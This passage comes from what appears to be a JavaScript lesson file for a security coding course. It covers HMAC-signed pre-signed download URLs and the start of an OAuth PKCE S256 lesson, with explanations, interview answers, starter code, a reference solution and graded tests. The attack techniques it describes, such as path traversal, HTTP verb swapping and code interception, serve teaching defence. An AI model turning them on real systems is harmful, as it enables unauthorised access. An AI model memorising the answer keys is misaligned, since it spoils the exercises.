      conceptExplanation: `<h4>Capability URLs Without Exposing Storage Credentials</h4>
<p>Never stream private compliance PDFs or trade statements through Node/Mendix server RAM or make S3 buckets public! Instead, issue a short-lived <strong>Pre-Signed Capability URL</strong> binding canonical resource path + HTTP method + expiration + HMAC signature:</p>
<pre><code>GET\n/reports/tenant-a/statement-2026.pdf\n1700000600</code></pre>
<p>Because the HMAC covers the exact <code>method</code>, normalized <code>path</code>, and <code>expiresSec</code>, tampering with any character—e.g. changing <code>tenant-a</code> to <code>tenant-b</code> or extending <code>expires</code>—breaks verification immediately.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Presigned S3 URLs vs Proxy FileDocument Streaming',
        explanation: 'Streaming 50MB compliance reports via Mendix FileDocument download microflows ties up JVM threads. Issuing 60-second HMAC-signed S3/CloudFront URLs offloads binary downloads securely to the edge.'
      },
      interviewQuestion: {
        targetFirms: 'Amazon S3, Cloudflare, Dropbox, Figma',
        question: 'Why must a Pre-Signed URL signature cover the HTTP method (`GET` vs `PUT`) and canonical path, and what happens if a user shares it?',
        whatInterviewerExpects: 'Preventing a `GET` signed URL from being replayed as a `PUT` overwrite; canonicalizing path segments stops `/a/../b` tampering; pre-signed URLs are bearer capability tokens so keep TTL short (30–120s) and never log query signatures.',
        trapToAvoid: 'Signing only `path + expires` without binding the HTTP verb (`GET` vs `PUT`).',
        modelAnswer: '<p>A signature covering only resource path and expiration allows someone granted a <code>PUT</code> upload URL to invoke <code>GET</code> (or vice versa on permissive gateways). Signing <code>METHOD + "\\n" + canonicalPath + "\\n" + expiresSec</code> binds verb, path, and expiry together. Because pre-signed URLs act as bearer secrets, keep TTL brief (e.g. 60s) and strip query params from access logs.</p>'
      },
      beginnerGuide: [
        "<h4>Why Pre-Signed Capability URLs Exist</h4>",
        "<p>Suppose your fintech app generates 50MB PDF compliance reports stored in private S3 buckets. If you stream those 50MB files through your Node.js or Mendix application server, 100 concurrent downloads instantly saturate your server RAM and network threads! Conversely, making the S3 bucket public exposes every customer's private statements to the world.</p>",
        "<h4>Real-World Exploits Without Strict Canonical Binding</h4>",
        "<p>If a naive pre-signed URL signs only the filename (<code>/reports/r1.pdf</code>) and expiry without binding the HTTP verb (<code>GET</code> vs <code>PUT</code>) or canonicalizing paths, attackers can either replay a read URL as a <code>PUT</code> overwrite or exploit path traversal (<code>/reports/public/../admin.pdf</code>) if the signer and verifier normalize paths differently.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Normalize/Canonicalize the path first:</strong> Reject <code>..</code>, <code>//</code>, or unnormalized segments so signer and verifier hash the exact same resource string.</li>",
        "  <li><strong>Bind verb, path, and expiry:</strong> Compute <code>HMAC(secret, method + \"\\n\" + canonicalPath + \"\\n\" + expiresSec)</code>.</li>",
        "  <li><strong>Keep TTL short (30–120 seconds):</strong> Pre-signed URLs are bearer secrets—anyone holding the link before expiry can download the file.</li>",
        "  <li><strong>Verify expiry + constant-time signature on fetch:</strong> Reject expired links and verify HMAC before streaming bytes.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix FileDocuments stream binary bytes right through the Mendix Runtime JVM and database/storage adapter, consuming server threads on large exports. Enterprise Mendix apps generate short-lived AWS S3 pre-signed URLs via the AWS S3 Connector and redirect clients directly to S3/CloudFront.",
        inFullStack: "Full-stack APIs authorize ownership in Node/Next.js first, then mint a 60-second signed S3/R2/CloudFront capability URL (binding method, canonical key, and <code>Content-Disposition: attachment</code>) so edge CDNs stream the file at zero API compute cost.",
        mentalBridge: "Authorize the user in your API, then hand them a 60-second cryptographically signed VIP pass straight to object storage—never proxy gigabytes through application threads."
      },
      realtimeExample: {
        title: "NexusTrade Compliance Statement Signed CDN Edge Guard",
        scenario: "In a CloudFront Function / Edge proxy protecting private trade statements, the edge verifies the short-lived HMAC capability URL before serving cached objects without waking the origin API.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function signDownloadCapability(secret, method, objectPath, ttlSec = 60) {",
          "  if (objectPath.includes('..') || !objectPath.startsWith('/')) {",
          "    throw new Error('UNSAFE_OBJECT_PATH');",
          "  }",
          "  const expires = Math.floor(Date.now() / 1000) + ttlSec;",
          "  const canonical = `${method.toUpperCase()}\\n${objectPath}\\n${expires}`;",
          "  const sig = crypto.createHmac('sha256', secret).update(canonical).digest('base64url');",
          "  return `${objectPath}?expires=${expires}&sig=${sig}`;",
          "}"
        ].join('\n'),
        walkthrough: "Notice the signer enforces leading-slash canonical paths without <code>..</code> traversal and binds <code>method</code>, <code>objectPath</code>, and <code>expires</code> separated by newlines inside the HMAC—preventing verb swapping or expiry tampering."
      },
      interviewQuestions: [
        {
          targetFirms: "Amazon S3, Cloudflare, Dropbox, Figma",
          question: "Why must a Pre-Signed URL signature cover the HTTP method (`GET` vs `PUT`) and canonical path, and what happens if a user shares it?",
          whatInterviewerExpects: "Preventing a `GET` signed URL from being replayed as a `PUT` overwrite; canonicalizing path segments stops `/a/../b` tampering; pre-signed URLs are bearer capability tokens so keep TTL short (30–120s) and never log query signatures.",
          trapToAvoid: "Signing only `path + expires` without binding the HTTP verb (`GET` vs `PUT`).",
          modelAnswer: "<p>A signature covering only resource path and expiration allows someone granted a <code>PUT</code> upload URL to invoke <code>GET</code> (or vice versa on permissive gateways). Signing <code>METHOD + \"\\n\" + canonicalPath + \"\\n\" + expiresSec</code> binds verb, path, and expiry together. Because pre-signed URLs act as bearer secrets, keep TTL brief (e.g. 60s) and strip query params from access logs.</p>"
        },
        {
          targetFirms: "Amazon S3, Cloudflare, Dropbox",
          question: "If an attacker intercepts a valid 60-second pre-signed download URL in browser history or server access logs, can they download the file?",
          whatInterviewerExpects: "Yes—pre-signed URLs are bearer capability tokens! Mitigate by keeping TTL very short (30–60s), stripping query strings from CDN/proxy logs, setting <code>Referrer-Policy: no-referrer</code>, and setting <code>Content-Disposition: attachment</code>.",
          trapToAvoid: "Issuing 7-day pre-signed URLs for sensitive financial PDFs or logging full URLs with query signatures in Datadog.",
          modelAnswer: "<p>Yes, anyone holding a valid pre-signed URL before expiry can use it—just like a physical coat-check ticket. Production systems minimize exposure by issuing 30–60s TTLs on-demand right when the user clicks Download, scrubbing query parameters in access logs, and enforcing <code>Referrer-Policy: no-referrer</code>.</p>"
        },
        {
          targetFirms: "Figma, Stripe",
          question: "Why should pre-signed upload (<code>PUT</code>) URLs also sign strict <code>Content-Type</code> and <code>Content-Length</code> bounds?",
          whatInterviewerExpects: "Without signed constraints, a user granted a 1MB avatar upload URL could upload a 5GB file (storage DoS) or an HTML/SVG script payload served inline (stored XSS).",
          trapToAvoid: "Signing only path + expiry on client-direct upload URLs.",
          modelAnswer: "<p>If upload signatures omit <code>Content-Type</code> and <code>content-length-range</code> conditions, an attacker can upload a 10GB archive to spike your cloud bill or upload an executable <code>text/html</code> / SVG XSS payload into your bucket. Always bind max size, allowed MIME type, and serve user uploads from an isolated sandbox domain.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifySignedDownloadUrl(urlSpec, secret, nowSec)</code> using provided <code>_hmacSha256Hex</code>.</p>
<ul>
  <li><code>urlSpec</code>: <code>{ method: string, path: string, expiresSec: number, signatureHex: string }</code></li>
  <li>Canonical string to sign: <code>urlSpec.method.toUpperCase() + '\\n' + urlSpec.path + '\\n' + urlSpec.expiresSec</code>.</li>
  <li>Verify constant-time HMAC-SHA256 equality against <code>urlSpec.signatureHex</code> FIRST (mismatch → <code>{ valid: false, reason: 'INVALID_SIGNATURE' }</code>) so attackers cannot probe expiry on unsigned paths, then enforce <code>nowSec &lt;= urlSpec.expiresSec</code> (else <code>{ valid: false, reason: 'URL_EXPIRED' }</code>).</li>
</ul>`,
      functionName: 'verifySignedDownloadUrl',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

/**
 * @param {{ method: string, path: string, expiresSec: number, signatureHex: string }} urlSpec
 * @param {string} secret
 * @param {number} nowSec
 */
function verifySignedDownloadUrl(urlSpec, secret, nowSec) {
  // Implement Pre-Signed URL constant-time HMAC + expiration verifier
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

function verifySignedDownloadUrl(urlSpec, secret, nowSec) {
  const canonical = urlSpec.method.toUpperCase() + '\\n' + urlSpec.path + '\\n' + urlSpec.expiresSec;
  const expected = _hmacSha256Hex(secret, canonical);
  const sig = urlSpec.signatureHex || '';
  let diff = expected.length ^ sig.length;
  const maxL = Math.max(expected.length, sig.length);
  for (let i = 0; i < maxL; i++) {
    const ca = expected.length > 0 ? expected.charCodeAt(i % expected.length) : 0;
    const cb = sig.length > 0 ? sig.charCodeAt(i % sig.length) : 0;
    diff |= ca ^ cb;
  }
  if (diff !== 0) {
    return { valid: false, reason: 'INVALID_SIGNATURE' };
  }
  if (nowSec > urlSpec.expiresSec) {
    return { valid: false, reason: 'URL_EXPIRED' };
  }
  return { valid: true, reason: 'OK' };
}`,
      hints: [
        'Construct the canonical string with uppercase HTTP method and newline separators: <code>METHOD + "\\n" + path + "\\n" + expiresSec</code>.',
        'Check constant-time signature equality BEFORE checking <code>nowSec > urlSpec.expiresSec</code>.'
      ],
      tests: [
        {
          description: 'Approves valid GET pre-signed URL within expiration window',
          input: [
            { method: 'GET', path: '/reports/t1/ledger.pdf', expiresSec: 1700000600, signatureHex: 'ce80990bf73c971f49ec52105379891e7818da3d12ebd0af8dc1cc613ce9b669' },
            'cdn-signing-key',
            1700000100
          ],
          expected: { valid: true, reason: 'OK' }
        },
        {
          description: 'Rejects verb tampering (changing GET signature to PUT)',
          input: [
            { method: 'PUT', path: '/reports/t1/ledger.pdf', expiresSec: 1700000600, signatureHex: 'ce80990bf73c971f49ec52105379891e7818da3d12ebd0af8dc1cc613ce9b669' },
            'cdn-signing-key',
            1700000100
          ],
          expected: { valid: false, reason: 'INVALID_SIGNATURE' }
        },
        {
          description: 'Rejects expired pre-signed URL cleanly',
          input: [
            { method: 'GET', path: '/reports/t1/ledger.pdf', expiresSec: 1700000600, signatureHex: 'ce80990bf73c971f49ec52105379891e7818da3d12ebd0af8dc1cc613ce9b669' },
            'cdn-signing-key',
            1700000900
          ],
          expected: { valid: false, reason: 'URL_EXPIRED' }
        }
      ]
    },

    {
      id: 'sec-18',
      title: 'OAuth 2.0 PKCE S256 Challenge Verifier (RFC 7636)',
      tier: 'Tier 3: OAuth 2.0, OIDC, PKCE & Identity Federation',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Stopping Authorization Code Interception on SPAs &amp; Mobile Apps</h4>
<p>Public clients (React SPAs, mobile apps) cannot safely hold a <code>client_secret</code>—anyone inspecting the JS bundle or APK can extract it. Therefore, a malicious browser extension or rogue mobile intent handler intercepting the OAuth <code>code</code> redirect could exchange that code at <code>/oauth/token</code> unless bound by <strong>PKCE (Proof Key for Code Exchange, RFC 7636)</strong>:</p>
<ol>
  <li>Client generates a high-entropy random <code>code_verifier</code> (43–128 chars from <code>[A-Za-z0-9._~-]</code>) and retains it in memory.</li>
  <li>Client derives <code>code_challenge = BASE64URL(SHA256(ASCII(code_verifier)))</code> and sends it + <code>code_challenge_method=S256</code> on <code>/authorize</code>.</li>
  <li>Server stores <code>code_challenge</code> with the authorization code, then during <code>/token</code> verifies <code>S256(code_verifier) === storedChallenge</code> (always rejecting <code>plain</code> downgrade attacks!).</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: OIDC Module PKCE Code Challenge Flow',
        explanation: 'Modern OAuth 2.1 requires PKCE S256 for ALL clients, even confidential Mendix server-side apps, to bind authorization requests to token exchanges and prevent authorization code injection.'
      },
      interviewQuestion: {
        targetFirms: 'Okta, Auth0, Google, Stripe',
        question: 'Why did OAuth 2.1 deprecate the Implicit flow and mandate PKCE with S256 for React SPAs—and why must servers reject the plain challenge method?',
        whatInterviewerExpects: 'Implicit leaks access tokens in URL fragments (referrer/history/XSS exposure). Authorization Code + PKCE prevents token exposure in URLs and stops malicious extensions/redirect interceptors from redeeming stolen codes; S256 keeps stored challenges one-way if intercepted in authorize URLs.',
        trapToAvoid: 'Assuming PKCE replaces user authentication or accepting code_challenge_method=plain if the client downgrades.',
        modelAnswer: '<p>Implicit returns tokens straight in the URL hash fragment where browser history and scripts see them. <strong>Auth Code + PKCE S256</strong> hashes a client-held random <code>code_verifier</code> with SHA-256 before sending it on <code>/authorize</code>; if an attacker intercepts both the redirect <code>code</code> and authorization request, they still cannot recover <code>code_verifier</code>. Accepting <code>plain</code> destroys that one-way guarantee.</p>'
      },
      beginnerGuide: [
        "<h4>Why OAuth 2.0 PKCE Exists</h4>",
        "<p>When a React single-page app or mobile app logs a user in via Google or Okta, it cannot safely store a <code>client_secret</code>—anyone can open DevTools or unpack the mobile app to read it! Without a client secret, how does the OAuth server know the app exchanging the temporary authorization <code>code</code> is the exact same app that started the login?</p>",
        "<h4>Real-World Attacks Without PKCE</h4>",
        "<p>On mobile devices and desktop browsers, malicious apps or rogue browser extensions can register the same custom redirect URI scheme (<code>myapp://callback</code>) and intercept the OAuth authorization <code>code</code> in transit. Without <strong>PKCE (Proof Key for Code Exchange, RFC 7636)</strong>, the attacker immediately exchanges that stolen <code>code</code> for full access tokens!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Generate a secret <code>code_verifier</code>:</strong> Before redirecting to login, the client creates a 43–128 char high-entropy random string in memory.</li>",
        "  <li><strong>Send its one-way SHA-256 hash:</strong> The client computes <code>code_challenge = Base64URL(SHA256(code_verifier))</code> and sends it in the <code>/authorize</code> URL with <code>code_challenge_method=S256</code>.</li>",
        "  <li><strong>Reject <code>plain</code> downgrades:</strong> The server stores the challenge and rejects <code>plain</code> so anyone intercepting the authorize URL still cannot reverse the verifier.</li>",
        "  <li><strong>Prove possession on <code>/token</code>:</strong> When exchanging the <code>code</code>, the client sends the original <code>code_verifier</code>; the server re-hashes it and checks constant-time equality with the stored challenge.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "The Mendix Marketplace OIDC SSO module supports PKCE S256 configuration on client registrations, storing the temporary <code>CodeVerifier</code> on the transient <code>LoginState</code> entity linked to the user session before redirecting to Azure Entra or Okta.",
        inFullStack: "Modern OAuth 2.1 requires PKCE S256 for BOTH public SPAs and confidential Next.js/Express BFF servers—protecting confidential clients against authorization code injection too.",
        mentalBridge: "PKCE is a temporary one-time lock-and-key per login attempt: you hand the auth server a locked padlock (<code>SHA256</code> challenge) up front, then prove you hold the secret key (<code>code_verifier</code>) at token exchange."
      },
      realtimeExample: {
        title: "NexusTrade OAuth 2.1 Authorization Server PKCE Verifier",
        scenario: "During <code>POST /oauth/token</code>, NexusTrade verifies the stored <code>S256</code> challenge against the incoming <code>code_verifier</code> using constant-time comparison and enforces minimum verifier length (43 chars).",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function verifyAuthorizationCodePkce(authCodeRow, codeVerifier) {",
          "  if (authCodeRow.method !== 'S256') {",
          "    throw new Error('PKCE_S256_REQUIRED');",
          "  }",
          "  if (typeof codeVerifier !== 'string' || codeVerifier.length < 43 || codeVerifier.length > 128) {",
          "    throw new Error('INVALID_CODE_VERIFIER_LENGTH');",
          "  }",
          "  const computed = crypto.createHash('sha256').update(codeVerifier).digest('base64url');",
          "  const a = Buffer.from(computed);",
          "  const b = Buffer.from(authCodeRow.challenge);",
          "  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {",
          "    throw new Error('PKCE_CHALLENGE_MISMATCH');",
          "  }",
          "}"
        ].join('\n'),
        walkthrough: "Notice the server explicitly bans <code>plain</code> challenges, enforces RFC 7636 verifier bounds (43–128 chars), and compares the computed Base64URL SHA-256 digest in constant time so even a valid stolen authorization code is worthless without the original verifier."
      },
      interviewQuestions: [
        {
          targetFirms: "Okta, Auth0, Google, Stripe",
          question: "Why did OAuth 2.1 deprecate the Implicit flow and mandate PKCE with S256 for React SPAs—and why must servers reject the plain challenge method?",
          whatInterviewerExpects: "Implicit leaks access tokens in URL fragments (referrer/history/XSS exposure). Authorization Code + PKCE prevents token exposure in URLs and stops malicious extensions/redirect interceptors from redeeming stolen codes; S256 keeps stored challenges one-way if intercepted in authorize URLs.",
          trapToAvoid: "Assuming PKCE replaces user authentication or accepting code_challenge_method=plain if the client downgrades.",
          modelAnswer: "<p>Implicit returns tokens straight in the URL hash fragment where browser history and scripts see them. <strong>Auth Code + PKCE S256</strong> hashes a client-held random <code>code_verifier</code> with SHA-256 before sending it on <code>/authorize</code>; if an attacker intercepts both the redirect <code>code</code> and authorization request, they still cannot recover <code>code_verifier</code>. Accepting <code>plain</code> destroys that one-way guarantee.</p>"
        },
        {
          targetFirms: "Okta, Auth0, Google",
          question: "Why does OAuth 2.1 recommend PKCE even for confidential backend servers (BFFs) that already hold a <code>client_secret</code>?",
          whatInterviewerExpects: "Preventing Authorization Code Injection attacks: even if an attacker cannot forge a <code>client_secret</code>, they could inject a victim authorization code into their own confidential client session unless PKCE binds the code to the initiating client session.",
          trapToAvoid: "Saying confidential servers with a <code>client_secret</code> gain zero security benefit from PKCE.",
          modelAnswer: "<p><code>client_secret</code> authenticates the client application, not the individual login flow. In an <strong>Authorization Code Injection</strong> attack, a thief grabs a legitimate code and feeds it into a confidential BFF callback. Because PKCE binds the code to a per-flow <code>code_verifier</code> held in the initiator's session, the injection fails.</p>"
        },
        {
          targetFirms: "Stripe, Cloudflare",
          question: "Where should a React SPA + Auth BFF store the <code>code_verifier</code> between redirecting to the IdP and receiving the callback?",
          whatInterviewerExpects: "In an encrypted/HttpOnly short-lived cookie or server-side Redis session keyed by the OAuth <code>state</code> parameter (never exposed in URL query strings or readable JS state if BFF handles the flow).",
          trapToAvoid: "Putting <code>code_verifier</code> in URL query params or leaking it in analytics telemetry.",
          modelAnswer: "<p>In a BFF architecture, store the <code>code_verifier</code> server-side in Redis (or a signed, encrypted <code>HttpOnly; SameSite=Lax</code> transaction cookie) keyed by the single-use <code>state</code> ID so the browser JavaScript never touches either the <code>code_verifier</code> or the resulting tokens.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifyPkceChallenge(codeVerifier, storedChallenge, method)</code> using the provided UTF-8, SHA-256, and Base64URL helpers.</p>
<ul>
  <li>Reject if <code>method !== 'S256'</code> with <code>{ verified: false, reason: 'PLAIN_DOWNGRADE_FORBIDDEN', computedChallenge: null }</code>.</li>
  <li>Validate <code>typeof codeVerifier === 'string'</code>, length between <code>43</code> and <code>128</code> inclusive, matching <code>/^[A-Za-z0-9._~-]+$/</code>; else return <code>{ verified: false, reason: 'INVALID_VERIFIER_FORMAT', computedChallenge: null }</code>.</li>
  <li>Compute <code>computedChallenge = _base64UrlEncodeBytes(_sha256Bytes(_utf8Bytes(codeVerifier)))</code> and constant-time compare against <code>storedChallenge</code>.</li>
  <li>Return <code>{ verified: true, reason: 'OK', computedChallenge }</code> or <code>{ verified: false, reason: 'CHALLENGE_MISMATCH', computedChallenge }</code>.</li>
</ul>`,
      functionName: 'verifyPkceChallenge',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _sha256Bytes(inputBytes) {
